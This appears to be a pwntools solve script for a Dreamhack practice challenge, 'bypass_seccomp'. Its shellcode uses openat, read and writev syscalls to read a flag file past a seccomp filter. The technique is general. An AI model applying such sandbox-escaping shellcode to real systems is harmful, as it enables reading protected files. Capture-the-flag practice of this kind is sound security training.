#!/usr/bin/python3

from pwn import *

exe = ELF("./bypass_seccomp")

context.binary = exe

s   = lambda data: p.send(data)
sa  = lambda msg, data: p.sendafter(msg, data)
sl  = lambda data: p.sendline(data)
sla = lambda msg, data: p.sendlineafter(msg, data)
sn  = lambda num: p.send(str(num).encode())
sna = lambda msg, num: p.sendafter(msg, str(num).encode())
sln = lambda num: p.sendline(str(num).encode())
slna = lambda msg, num: p.sendlineafter(msg, str(num).encode())
def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''
        b*main+161  
        c
        ''')
        input()


if args.REMOTE:
    p = remote('host3.dreamhack.games', 9606)
else:
    p = process([exe.path])
GDB()
shellcode = asm(
    '''
    mov rdi, -100
    mov rax, 113668128124718
    push rax
    mov rsi, rsp
    xor rdx, rdx
    mov rax, 0x101
    syscall

    mov rdi, rax
    mov rsi, rsp
    mov rdx, 0x100
    xor rax, rax
    syscall

    mov rcx, rsp
    mov rdi, 0x100
    push rdi
    push rcx
    mov rdi, 1
    mov rsi, rsp
    mov rdx, 1
    mov rax, 20
    syscall
    ''', arch='amd64'
)
sa(b'shellcode: ', shellcode)



p.interactive()

